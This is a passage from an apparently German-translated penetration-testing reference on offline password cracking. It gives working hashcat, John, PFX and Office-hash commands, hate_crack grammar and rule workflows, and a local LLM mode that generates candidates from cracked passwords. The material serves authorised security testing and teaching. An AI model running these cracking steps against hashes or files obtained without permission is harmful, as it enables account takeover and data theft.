hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/>
# Remove that line and rezip the file
zip -r file.xls .
```

### PFX-Zertifikate

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## Werkzeuge

**Hash-Beispiele:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### Hash-identifier

```bash
hash-identifier
> <HASH>
```

### Wordlists

- **Rockyou**
- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - Passwords**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### **Tools zur Wordlist-Generierung**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor)**:** Fortschrittlicher Keyboard-Walk-Generator mit konfigurierbaren Basiszeichen, Tastaturlayout und Routen.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### John mutation

Lies _**/etc/john/john.conf**_ und konfiguriere es

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### Hashcat-Angriffe

- **Wordlist attack** (`-a 0`) mit Regeln

**Hashcat** wird bereits mit einem **Ordner mit Regeln** geliefert, aber du findest [**hier weitere interessante Regeln**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules).

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### Regeldateien erläutern und analysieren

Hashcat-Regeln führen Opcodes von links nach rechts aus. Das lässt sich leicht falsch verstehen, wenn Operationen an Position null ausgeführt werden: `^e ^h ^t` stellt zuerst `e`, dann `h` und schließlich `t` voran und ändert dadurch `password` in `thepassword`. Ersetzungen vergleichen Bytes unter Beachtung der Groß- und Kleinschreibung. Eine Regel wie `sa@` bewirkt also bei einem großgeschriebenen `A` nichts. Teste unbekannte Regeln mit repräsentativen Basewords in Klein-, Groß- und gemischter Schreibweise, bevor du GPU-Zeit dafür aufwendest.<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta) kann jeden Zwischenkandidaten anzeigen und die Opcode-Verteilung einer vollständigen Regeldatei zusammenfassen. Statische Opcode-Zählungen zeigen, ob eine Datei hauptsächlich Zeichen anhängt, voranstellt, ersetzt oder abschneidet. Sie beweisen nicht, dass eine Regel ein Passwort knacken wird, helfen aber dabei, einen Regelsatz auszuwählen, der zu den beobachteten Passwortmustern der Zielgruppe passt.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### Redundante Regeln mit Debug-Logs reduzieren

Der Debug-Modus von Hashcat zeichnet Regeltransformationen getrennt von der normalen Status- und Ergebnisausgabe auf. Modus `4` schreibt `baseword:rule:candidate`; Modus `5` fügt die Quell-Wordlist hinzu. Setze `--debug-file` immer explizit. Andernfalls öffnet Hashcat `hashcat.debugfile` in seinem Profilverzeichnis, und eine Umleitung von stdout erfasst den Konsolenstream statt dieser Einträge. Debug-Dateien werden im Append-Modus geöffnet. Entferne daher vor einer neuen Messung eine alte Datei oder rotiere sie, und schütze sie, da sie Klartext-Basewords und Kandidaten enthält.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

Verwende `frequency`, um die am häufigsten angewendeten Regeln zu finden, `basewords`, um die Abdeckung unterschiedlicher Eingaben zu messen, und `candidates`, um unterschiedliche Ausgaben zu zählen. Das Ranking der Kandidaten ist in der Regel der beste Ausgangspunkt zum Kürzen, da eine häufig angewendete Regel dennoch viele Eingaben auf doppelte Kandidaten reduzieren kann. Kopiere die wertvollsten Regeln in eine kleinere Datei, führe sie erneut gegen die verbleibenden Hashes aus und vergleiche die Berichte der einzelnen Durchläufe. Mode `5` zeigt außerdem, ob jede Quell-Wordlist nützliche Basewords beiträgt. Erzwinge das Parsing mit `--debug-mode 4` oder `--debug-mode 5`, wenn Doppelpunkte in den Daten die automatische Erkennung mehrdeutig machen.<sup>[[6]](#references)[[9]](#references)</sup>

- **Wordlist combinator**-Angriff

Mit hashcat lassen sich **2 Wordlists zu einer kombinieren**.\
Wenn Liste 1 das Wort **„hello“** und die zweite Liste zwei Zeilen mit den Wörtern **„world“** und **„earth“** enthielte, würden die Wörter `helloworld` und `helloearth` generiert.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### Grammar-gesteuerte Kombinator-Angriffe (Beispiel mit verschlüsseltem Office-Dokument)

Ein Passwort kann lang sein und mehrere Zeichenklassen enthalten, aber dennoch einen kleinen **effektiven Suchraum** haben, wenn es einer bekannten Grammatik folgt. Bei einem verschlüsselten Office-Dokument, das im Rahmen eines autorisierten Assessments erlangt wurde, extrahiert `office2john.py` den Passwort-Verifizierungsdatensatz. Dadurch sind lokale Rateversuche ohne Online-Sperren, Drosselung oder MFA möglich. Die Dokumentverschlüsselung wird dadurch nicht umgangen.<sup>[[2]](#references)[[5]](#references)</sup>

Entferne das Dateinamenfeld, das John voranstellt, damit Hashcat nur den Verifier erhält:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

Wähle `-m` anhand des extrahierten Präfixes statt anhand der Dateierweiterung aus. Hashcat ordnet `$office$*2007*`, `$office$*2010*` und `$office$*2013*` den Modi `9400`, `9500` und `9600` zu; Datensätze im Legacy-Format `$oldoffice$0/$1` und `$oldoffice$3/$4` verwenden die Modi `9700` beziehungsweise `9800`.<sup>[[3]](#references)</sup>

Wenn Informationen aus der Wiederverwendung von Passwörtern, Richtlinien, Hinweisen oder von Personen, die mit dem Benutzer vertraut sind, eine Grammatik wie `<word><number><optional !><word>` erkennen lassen, erstelle aus dem unabhängig aufzählbaren Präfix das linke Wörterbuch. Dieses Beispiel testet Zahlen von `0` bis `99`; passe den Bereich und die Transformationen anhand von Erkenntnissen aus der Bewertung an.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Der Hashcat-Angriffsmodus `1` hängt jede Zeile des rechten Wörterbuchs an jede Zeile des linken Wörterbuchs an. Dateien mit `L` bzw. `R` Zeilen ergeben daher vor dem Anwenden von Regeln `L × R` Kandidaten. Der folgende Befehl ist speziell für einen älteren `$oldoffice$3/$4`-Eintrag vorgesehen; ändere den Modus für andere Office-Formate.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

Dieses Preprocessing-Muster lässt sich auf andere offline überprüfbare Formate übertragen: Zähle nur plausible Schreibweisen mit unterschiedlicher Groß- und Kleinschreibung, Datumsangaben, Trennzeichen, Ziffern oder Satzzeichen für eine Komponente auf und kombiniere sie anschließend mit der übrigen Komponente, statt die nominelle Gesamtlänge per Brute-Force durchzuprobieren.<sup>[[4]](#references)[[5]](#references)</sup>

- **Mask attack** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### `.hcmask`-Dateien vor einem Lauf validieren

Eine fehlerhafte Zeile kann zwischen gültigen Masks übersehen werden. Validieren Sie daher die gesamte Datei und den geschätzten Keyspace, bevor Sie den Angriff starten. HashcatRosetta meldet die fehlerhafte Zeile und gibt einen Status ungleich null zurück, wenn eine Maske ungültig ist. Dadurch eignet sich die Prüfung für Skripte oder CI.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Mask-Dateien dürfen nicht mit generischen CSV- oder Textparsern normalisiert werden. Hashcat unterstützt benutzerdefinierte Zeichensätze `?1` bis `?8`, behandelt `#` nur dann als Kommentar, wenn es das erste Byte ist, und entfernt Backslash-Escapes in einem Durchgang, bevor `?`-Tokens interpretiert werden. Daher sind führende Leerzeichen vor `#` Maskendaten, und Escaping kann ändern, ob eine Sequenz ein Literal oder ein Zeichensatz-Token ist.<sup>[[6]](#references)[[9]](#references)</sup>

- Wordlist + Mask (`-a 6`) / Mask + Wordlist (`-a 7`)-Angriff

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### Zielgruppenspezifisch trainierte Hashcat-Durchläufe mit hate_crack

[hate_crack](https://github.com/trustedsec/hate_crack) steuert lokale Hashcat-Durchläufe, sobald du über eine Hash-Datei verfügst und den Hashcat-Modus kennst. Hashcat selbst muss separat installiert werden. Klone das Repository mit Submodulen, führe `make` aus und starte anschließend eine interaktive Sitzung. Der Beispielmodus `1000` steht für NTLM und ist kein universeller Standardwert. Bei vorhandenen Klonen musst du vor der Verwendung der Optionen PCFG und PRINCE-LING `git submodule update --init --recursive` ausführen.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**Lerne eine Grammatik aus wiederhergestellten Klartexten.** Führe zunächst einen Dictionary-/Rule-Durchlauf aus und trainiere dann `pcfg_cracker` mit zielrelevanten Klartexten. Setze `pcfgRuleset` in `config.json` auf das trainierte Ruleset und wähle PCFG (Menü `20`), um wahrscheinliche Strukturen an Hashcat zu streamen, oder PRINCE-LING (`21`), um eine grammatikgesteuerte PRINCE-Basisliste zu erstellen. Begrenze die beiden Generatoren mit `pcfgMaxCandidates` und `pcfgPrinceLingMaxCandidates`; hate_crack trainiert die Grammatik nicht für dich. PCFG lernt die Wahrscheinlichkeit von Strukturen wie Basiswort plus Ziffern und Symbolen, im Gegensatz zur festen Grammatik im [Combinator-Beispiel](#grammar-driven-combinator-attacks-encrypted-office-example).<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**Leite Regeln aus bekannten Passwörtern rückwärts ab.** Spoonman (Menü `22`) verarbeitet einen Klartext-Korpus, einschließlich der aktuellen, nicht leeren `.out`-Datei der Sitzung, und leitet daraus Basiswörter in Kleinbuchstaben sowie Hashcat-Regeln ab, die die beobachteten Passwörter rekonstruieren. Die Regeln werden danach sortiert, wie viele Passwörter aus dem Korpus sie reproduzieren. Beginne mit der Stufe für 50 % Abdeckung und erweitere sie nur, wenn sich der zusätzliche Keyspace rechtfertigt. Kombiniere abgeleitete Basiswörter mit anderen relevanten Wortlisten, wenn die Abdeckung durch einen fehlenden Wortstamm und nicht durch die Mutation begrenzt wird. Hashcat akzeptiert höchstens 31 Funktionen pro Regel, und sein Positionsalphabet unterstützt nur die Indizes `0`–`35`; wenn sich ein Passwort nicht kodieren lässt, verwendet Spoonman ein wörtliches Basiswort und eine No-op-Regel. Sehr große Korpora können den begrenzten Speicher des Zählers ausschöpfen. Orientiere dich daher an der gemeldeten Abdeckung, statt eine vollständige Rekonstruktion anzunehmen. Lies [Hashcat rule behavior](#explain-and-profile-rule-files), bevor du die Ausgabe unabhängig weiterverwendest.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**Wähle einen Generator passend zu den verfügbaren Hinweisen.** OMEN (`13`) trainiert anhand einer Passwortliste ein Zeichenübergangsmodell und zählt Kandidaten in Wahrscheinlichkeitsreihenfolge auf, begrenzt durch `omenMaxCandidates`. Markov-Brute-Force (`15`) kann stattdessen aus den aktuellen `.out`-Cracks oder einer ausgewählten Liste eine `.hcstat2`-Tabelle erstellen und einen inkrementellen Längenbereich testen. Wenn die Zielinformationen aus Prosa statt aus Passwörtern bestehen, verarbeitet N-gram (`16`) einen Korpus, auch als gzip-Eingabe, mit `ngramX.bin`; die Standardgruppengröße beträgt drei. Das sind Alternativen, nicht drei Kopien derselben Kandidatenliste.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**Erweitere nur kleine, plausible Pools.** Permutation (`17`) ordnet jedes Zeichen jedes Eingabeworts neu an. Daher ergeben sich schon aus einem einzigen Wort mit acht Zeichen `8!` Anordnungen. Combipow (`19`) erzeugt nicht leere Teilmengenkombinationen aus einem kurzen Passphrase-Wortpool; `-s` fügt Leerzeichen ein, und das Tool lehnt mehr als 63 Eingabezeilen ab. Combinator (`6`) kann mehrere Wortlisten mithilfe von Trennzeichen über `--sepFill` verbinden; die gewöhnliche Verkettung zweier Listen wird vom [nativen Hashcat combinator](#hashcat-attacks) oben abgedeckt.<sup>[[13]](#references)[[14]](#references)</sup>

**Plane Feedback-Angriffe mit Bedacht.** Fingerprint (`5`) erweitert iterativ neu geknackte Passwörter mit zunehmender Fragmentlänge, statt in jeder Runde den gesamten Korpus erneut zu erweitern. Sein Schwellenwert für den Kombinations-Keyspace überspringt einen zu umfangreichen `-a 1`-Durchlauf. Hybrid (`7`) testet zunächst kostengünstigere `?s?d`-Verzierungen, bevor es breitere `?a`-Masken am Anfang oder Ende ausprobiert; `hcatHybridMaxRuntime` begrenzt die Laufzeit. Das ist wichtig, weil die Kosten eines Hybrid-Durchlaufs der Größe der Wortliste multipliziert mit dem Masken-Keyspace entsprechen. Eine breite Maske auf einer großen Liste kann daher die anfänglichen Durchläufe bei Weitem übertreffen.<sup>[[13]](#references)[[14]](#references)</sup>

**Erzeuge Kandidaten aus wiederhergestellten Passwörtern mit einem lokalen LLM.** Nachdem ein erster Durchlauf eine nicht leere `<hashfile>.out`-Datei erzeugt hat, kann der LLM-Angriff von hate_crack (Hauptmenü `12`, Untermenü **Cracked passwords** `3`) zielspezifische Basiswörter, Jahreszahlen, Suffixe und Groß-/Kleinschreibung ableiten und anschließend neue Kandidaten an Hashcat übergeben. Bei kleinen Korpora können wiederhergestellte Klartexte in die Modellabfrage aufgenommen werden; größere Korpora werden stattdessen zu Statistiken zusammengefasst. Damit werden beobachtete Konventionen verallgemeinert, statt lediglich die oben genannten festen [Regeln](#explain-and-profile-rule-files) oder [Masken](#hashcat-attacks) erneut anzuwenden.<sup>[[13]](#references)[[14]](#references)</sup>

Konfiguriere in der `.env`-Datei von hate_crack ein bereits bereitgestelltes lokales Ollama-Modell; das Modell wird nicht automatisch heruntergeladen. `OLLAMA_NO_CLOUD=true` weist Cloud-Modelle und externe Endpunktadressen zurück. Ein localhost-Endpunkt allein reicht nicht aus: Ollama kann ein `-cloud`-Modell über einen Proxy remote ausführen, und Prompts können wiederhergestellte Klartexte oder Korpusstatistiken enthalten. Diese Einstellung erlaubt weiterhin Endpunkte in privaten Netzwerken und kann einen Transport-Proxy nicht ausschließen. Überprüfe daher den Inferenzpfad, bevor du Clientdaten sendest.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

Vergleiche die Kandidatenausbeute mit günstigeren Rule-, Masken- und auf das Ziel trainierten Durchläufen, bevor du ein größeres Budget einplanst. Das Modell generiert Kandidaten; Hashcat testet sie weiterhin gegen die Hashes.<sup>[[13]](#references)[[14]](#references)</sup>

#### Hashcat-Modi

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Linux-Hashes knacken – Datei /etc/shadow

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Windows-Hashes knacken

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

Gängige Anwendungshashes knacken

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Inside GoBruteforcer: KI-generierte Server-Standardeinstellungen, schwache Passwörter und auf Kryptowährungen ausgerichtete Kampagnen](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [John the Ripper: `office2john.py`](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Hashcat-Beispiel-Hashes und Microsoft-Office-Modi](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Hashcat combinator attack](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Nachlassplanung für Zugangsdaten](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [HashcatRosetta-Repository](https://github.com/bandrel/HashcatRosetta)
- [7] [Hashcat-Implementierung der Debug-Datei](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Hashcat-Befehlszeilenhilfe](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: Den Rosetta-Stein des Passwort-Crackings lesen](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [PCFG-Cracker-Repository und Verwendung](https://github.com/lakiw/pcfg_cracker)
- [11] [OMEN-Repository und Benutzerhandbuch](https://github.com/RUB-SysSec/OMEN)
- [12] [Ursprüngliches Spoonman-Issue und Design der Regelerstellung](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [hate_crack-Repository und Dokumentation zu Angriffen](https://github.com/trustedsec/hate_crack)
- [14] [Was ist neu in hate_crack seit 2.0](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [LLM-Zielrichtlinie von hate_crack](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [Verwendung von bkcrack](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [bkcrack-Tutorial zu Known-plaintext](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
{{#include ../banners/hacktricks-training.md}}
